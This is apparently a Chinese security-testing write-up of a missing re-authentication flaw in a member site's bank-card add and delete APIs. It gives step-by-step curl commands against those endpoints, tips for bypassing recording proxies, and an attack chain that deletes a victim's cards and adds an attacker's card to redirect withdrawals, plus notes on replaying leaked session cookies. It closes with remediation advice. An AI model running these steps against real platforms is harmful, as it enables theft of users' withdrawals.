# MemberSite 提现收款银行卡写面零二次认证：SetCustBankInfo 追加 + DelCustBankInfo 精确删除（先删光再追加 = 收款路径改道）

## 0. 一句话
`/api/AccountStrict/SetCustBankInfo`（加卡）与 `/api/AccountStrict/DelCustBankInfo`（删卡）只校验 `.EA` 会话有效性，**无口令 / 无 OTP / 无 PIN / 无旧卡确认 / 无验证码**，且对象键（`sysId` / `accountNo` / `accountName`）完全由请求体决定。语义经实测钉死为「追加 + 可按对象键精确删除单张」，不是覆盖式改绑 ⇒ 持任一泄露会话即可「先删光受害者原卡 → 再追加自己的卡」两步把提现收款路径改道，且改密也止不住（会话不可吊销，见 §7）。

## 1. 前置条件
- 一个有效会员会话：`.EA.Public=<JWT>; .EA.Private=<86 字符 base64url>`（`POST /api/Site/SignInV2` 200 / errorCode 0 下发）。
- 固定头：`Content-Type: application/json`、`x-site-id: 101`（多站分发，漏了会跨品牌路由）。
- 每条请求带唯一 `?cb=<随机>`；串行 ≥2.3s。
- 直连：`curl --noproxy '*'` 或 `requests(trust_env=False)` / 裸 TCP 通道（`socks5h://127.0.0.1:<port>`）。平台 mitm 录制代理对该族常不可用且会改写响应 = 全阴性假结论。
- 只操任务内自控账号 + 明显测试卡号；不得对第三方账户做矩阵验证。

## 2. 源码/接口契约（实测）
```
POST /api/Account/GetCustBankInfo        (无 body)  → 读：data.bankInfoDetail[] / defAccountNo
POST /api/AccountStrict/SetCustBankInfo             → 写：{"accountName","sysId","accountNo","IFSCCode"}
POST /api/AccountStrict/DelCustBankInfo             → 写：{"sysId","accountNo","accountName"}
成功信封统一：200 / 161B / {"errorCode":0,...,"message":"Update Successfully"}
```

## 3. 五步定论（写-回读闭环，约 5 发）
```bash
H='https://<brand-host>'; SID=101
CX=(-H "x-site-id: $SID" -H 'Content-Type: application/json' \
    -H 'Cookie: .EA.Public=<JWT>; .EA.Private=<86char>')
CB(){ echo "cb=$(date +%s%N)$RANDOM"; }

# S1 取会话（若已有可跳）
curl -sS --noproxy '*' -X POST "$H/api/Site/SignInV2?$(CB)" -H 'Content-Type: application/json' \
  -d '{"userName":"<自控账号>","userpwd":"<base64口令>"}' -D - -o s1.json

# S2 写前基线（记 bankInfoDetail 条数/长度/md5）
curl -sS --noproxy '*' -X POST "${CX[@]}" "$H/api/Account/GetCustBankInfo?$(CB)" -o b0.json
wc -c b0.json          # 单卡基线本例 357B

# S3 加卡（唯一变量 = accountNo）
curl -sS --noproxy '*' -X POST "${CX[@]}" "$H/api/AccountStrict/SetCustBankInfo?$(CB)" \
  -d '{"accountName":"<自控姓名>","sysId":<银行id>,"accountNo":"<测试卡号B>","IFSCCode":""}' -w '\n[%{http_code} %{size_download}B]\n'

# S4 决定性回读：条数应从 1 → 2（本例 357B → 482B），同 sysId 下两张卡并列 ⇒ 追加语义
curl -sS --noproxy '*' -X POST "${CX[@]}" "$H/api/Account/GetCustBankInfo?$(CB)" -o b1.json
python3 -c "import json;d=json.load(open('b1.json'));print(len(d['data']['bankInfoDetail']),[x['accountNo'] for x in d['data']['bankInfoDetail']])"

# S5 删卡（对象键精确性）：必须只删指定那张，同 sysId 的另一张保留
curl -sS --noproxy '*' -X POST "${CX[@]}" "$H/api/AccountStrict/DelCustBankInfo?$(CB)" \
  -d '{"sysId":<银行id>,"accountNo":"<测试卡号B>","accountName":"<自控姓名>"}' -w '\n[%{http_code} %{size_download}B]\n'
curl -sS --noproxy '*' -X POST "${CX[@]}" "$H/api/Account/GetCustBankInfo?$(CB)" -o b2.json
wc -c b2.json          # 应回到 357B / 单卡
```

## 4. 判据档（四档互斥，必须同时拿齐）
| 观察 | 解读 |
|---|---|
| 写返回 200 + `errorCode:0` + `"Update Successfully"` | 仅表示受理，**不能单独定论**（同族 SetProfile 就有假成功，见 kb#29225） |
| 回读 length 增长且新增记录账号=我方卡号 | 真实落库 + **追加**语义（不是覆盖） |
| Del 后回读恰好少一条、同 sysId 另一张保留 | 删除真实落库 + **对象键精确** |
| 写响应出现 OTP/PIN/captcha/oldCard/verify 类错误码 | 存在二次认证，本条不成立 |

## 5. 跨会话持久复核（排除缓存/请求级回显）
重新 `POST /api/Site/SignInV2` 拿一对**全新** `.EA.Public/.EA.Private`（长度与上一条不同即证新会话），再回读 `GetCustBankInfo`：
- 仍为 482B / 两张 ⇒ 写入持久化在服务端账户对象，非会话内存、非回显。
- 退回 357B / 单卡 ⇒ 只是旧会话缓存，改道链不成立。

## 6. 危害链（先删光 → 再追加）
```
① DelCustBankInfo 逐个删除受害者原卡（每个只需 sysId + accountNo + accountName，均从 GetCustBankInfo 明文可得）
② SetCustBankInfo 追加自己的卡
③ 受害者后续提现资金落入我方账户
```
叠加同族既证前置（递进引用，勿合并）：
- `.EA` 会话可由 SSR 正文内联的 `.EA.Private` 明文完整复刻（16 个模板）⇒ 拿到一次页面/日志/截图里的会话即可复用；
- 该会话不可吊销（改密/登出后仍有效）⇒ 受害者改密无法止损；
- 持会话可免旧口令改密。

## 7. 影响边界（不超卖）
已实证（自控账号 A，加卡/删卡/持久三档均有正控）：写面零二次认证、追加语义、对象键精确删除、跨会话持久。
未实证：B 会话持 A 对象键的跨账户矩阵；未触发任何真实提现；不声称已可对第三方账户批量改道。
定级 high（而非 critical）：受影响对象是资金流向本身、写面无再认证，属确定性可复现的访问控制缺失；但由于只在自控账号验证、未做跨账户，故不升 critical。

## 8. 证伪条件（均已实测排除）
1. 换号后回读仍是单卡且 accountNo 变为新值 ⇒ 是覆盖语义，「两步改道」应改写为「一步静默替换」（实测 482B/两张 ⇒ 追加）。
2. Del 后回读仍含该卡 ⇒ 删除未落地（实测已消失）。
3. 新会话回读回到单卡 ⇒ 只是旧会话缓存（实测仍两张）。
4. 写请求回 OTP/PIN/captcha/oldCard ⇒ 存在二次认证，本条不成立（实测三次写全 ec0 且 body 无任何验证字段要求）。

## 9. 常见假阴性 / 坑
1. **手工拼接 Cookie 串**：把 Set-Cookie 的 `.EA.Public/.EA.Private` 手拼成 Cookie 头常得 401 / `errorCode 114 "JWT Authentication Failed"`（198B）——这是会话串接伪影，不是端点鉴权行为。正确做法用 cookie jar（`-c/-b`）或重新 SignInV2 取整对。
2. 漏 `x-site-id` → 跨品牌路由，回包形态全乱。
3. 走录制型代理 → 响应被改写，三档同形，得出「写面无差异」的错结论。
4. 只看 `errorCode:0` 就报「可改绑」→ 本族存在假成功端点（SetProfile），必须做写-回读。
5. 用 `accountName` 与实际户名不一致的卡去测：本族未做户名一致性核验，但若目标做了会回业务错误码，别误判成端点不可用。
6. 拿真实第三方卡号测试 → 违规；只用公开测试 BIN。

## 10. 修复建议
SetCustBankInfo / DelCustBankInfo 增加再认证（口令或 OTP）+ 变更通知；删除与新增合并视为一次「收款账户变更」高风险操作，加冷静期（如 24h 内禁止提现到新卡）与人工复核；服务端按会话 custId 反查账户，禁止用请求体对象键直接定位记录。